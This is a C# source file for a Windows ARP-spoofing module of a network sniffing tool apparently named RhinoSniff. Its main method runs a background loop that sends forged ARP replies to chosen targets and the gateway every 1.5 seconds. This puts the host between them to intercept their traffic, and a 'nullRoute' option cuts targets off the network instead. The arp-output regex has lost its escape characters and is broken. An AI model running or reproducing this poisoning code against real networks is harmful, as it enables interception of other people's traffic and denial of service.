using System.Net;
using System.Net.NetworkInformation;
using System.Runtime.InteropServices;
using System.Text.RegularExpressions;
using PacketDotNet;
using RhinoSniff.Core.Interfaces;
using RhinoSniff.Core.Models;
using RhinoSniff.Core.Services;
using SharpPcap;

namespace RhinoSniff.Platform.Windows;

public sealed class WindowsArpSpoofProvider : IArpSpoofProvider
{
    [DllImport("iphlpapi.dll", ExactSpelling = true)]
    private static extern int SendARP(int destIp, int srcIp, byte[] macAddr, ref int phyAddrLen);

    private Thread? _worker;
    private volatile bool _stop;

    public bool IsRunning { get; private set; }
    public bool SupportsActiveSpoof => OperatingSystem.IsWindows();
    public string StatusMessage { get; private set; } = "Idle";
    public event Action<string>? StatusChanged;

    public async Task<ArpGatewayInfo> GetGatewayAsync(AdapterInfo adapter, CancellationToken ct = default)
    {
        var info = new ArpGatewayInfo
        {
            InterfaceName = adapter.Name,
            LocalIp = adapter.IpAddress,
            LocalMac = adapter.MacAddress,
            GatewayIp = adapter.Gateway
        };

        if (OperatingSystem.IsWindows() && IPAddress.TryParse(info.GatewayIp, out var gwIp))
        {
            var mac = await Task.Run(() => ResolveMac(gwIp), ct).ConfigureAwait(false);
            if (mac != null)
                info.GatewayMac = FormatMac(mac);
        }

        return info;
    }

    public async Task<IReadOnlyList<ArpTarget>> ScanNeighborsAsync(AdapterInfo adapter, bool deepSweep, CancellationToken ct = default)
    {
        if (deepSweep && !string.IsNullOrWhiteSpace(adapter.IpAddress))
        {
            var parts = adapter.IpAddress.Split('.');
            if (parts.Length == 4)
            {
                var prefix = $"{parts[0]}.{parts[1]}.{parts[2]}";
                var sem = new SemaphoreSlim(32);
                var sweep = Enumerable.Range(1, 254).Select(async i =>
                {
                    await sem.WaitAsync(ct).ConfigureAwait(false);
                    try
                    {
                        using var p = new Ping();
                        await p.SendPingAsync($"{prefix}.{i}", 200).ConfigureAwait(false);
                    }
                    catch { }
                    finally { sem.Release(); }
                });
                try { await Task.WhenAll(sweep).ConfigureAwait(false); } catch { }
            }
        }

        var list = new List<ArpTarget>();
        var (_, stdout, _) = await ProcessRunner.RunAsync("arp", "-a", ct).ConfigureAwait(false);
        foreach (var line in stdout.Split('\n', StringSplitOptions.RemoveEmptyEntries))
        {
            var m = Regex.Match(line, @"^s*(d+.d+.d+.d+)s+([0-9a-fA-F-]{17})s+(S+)");
            if (!m.Success) continue;
            list.Add(new ArpTarget
            {
                Ip = m.Groups[1].Value,
                Mac = m.Groups[2].Value.Replace('-', ':').ToUpperInvariant(),
                State = m.Groups[3].Value
            });
        }
        return list;
    }

    public Task<bool> StartAsync(AdapterInfo adapter, ArpGatewayInfo gateway, IReadOnlyList<ArpTarget> targets, bool nullRoute, CancellationToken ct = default)
    {
        Stop();
        if (!OperatingSystem.IsWindows())
        {
            SetStatus("Windows ARP provider requires Windows.");
            return Task.FromResult(false);
        }

        if (!IPAddress.TryParse(gateway.GatewayIp, out var gwIp) || string.IsNullOrWhiteSpace(gateway.GatewayMac) ||
            !PhysicalAddress.TryParse(gateway.GatewayMac.Replace(":", ""), out var gwMac) || targets.Count == 0)
        {
            SetStatus("Gateway IP/MAC and at least one target are required.");
            return Task.FromResult(false);
        }

        var dev = CaptureDeviceList.Instance.FirstOrDefault(d => d.Name == adapter.Id);
        if (dev == null)
        {
            SetStatus("Capture device not found (Npcap required).");
            return Task.FromResult(false);
        }

        var localMac = dev.MacAddress;
        if (localMac == null)
        {
            SetStatus("Could not read adapter MAC address.");
            return Task.FromResult(false);
        }

        _stop = false;
        IsRunning = true;
        SetStatus($"Running for {targets.Count} target(s)");

        _worker = new Thread(() =>
        {
            try
            {
                dev.Open(DeviceModes.Promiscuous, 250);
                while (!_stop)
                {
                    foreach (var t in targets)
                    {
                        if (!IPAddress.TryParse(t.Ip, out var targetIp)) continue;
                        if (!PhysicalAddress.TryParse(t.Mac.Replace(":", ""), out var targetMac)) continue;

                        var toTarget = new EthernetPacket(localMac, targetMac, EthernetType.Arp)
                        {
                            PayloadPacket = new ArpPacket(ArpOperation.Response, targetMac, targetIp, localMac, gwIp)
                        };
                        dev.SendPacket(toTarget);

                        if (!nullRoute)
                        {
                            var toGw = new EthernetPacket(localMac, gwMac, EthernetType.Arp)
                            {
                                PayloadPacket = new ArpPacket(ArpOperation.Response, gwMac, gwIp, localMac, targetIp)
                            };
                            dev.SendPacket(toGw);
                        }
                    }
                    Thread.Sleep(1500);
                }
            }
            catch (Exception ex)
            {
                SetStatus($"ARP error: {ex.Message}");
            }
            finally
            {
                try { dev.Close(); } catch { }
                IsRunning = false;
            }
        })
        {
            IsBackground = true,
            Name = "RhinoSniff-ARP"
        };
        _worker.Start();
        return Task.FromResult(true);
    }

    public void Stop()
    {
        _stop = true;
        try { _worker?.Join(1500); } catch { }
        _worker = null;
        IsRunning = false;
        SetStatus("Stopped");
    }

    private static PhysicalAddress? ResolveMac(IPAddress ip)
    {
        try
        {
            var dest = BitConverter.ToInt32(ip.GetAddressBytes(), 0);
            var mac = new byte[6];
            var len = mac.Length;
            return SendARP(dest, 0, mac, ref len) == 0 ? new PhysicalAddress(mac) : null;
        }
        catch { return null; }
    }

    private static string FormatMac(PhysicalAddress mac) =>
        string.Join(":", mac.GetAddressBytes().Select(b => b.ToString("X2")));

    private void SetStatus(string msg)
    {
        StatusMessage = msg;
        StatusChanged?.Invoke(msg);
    }

    public void Dispose() => Stop();
}
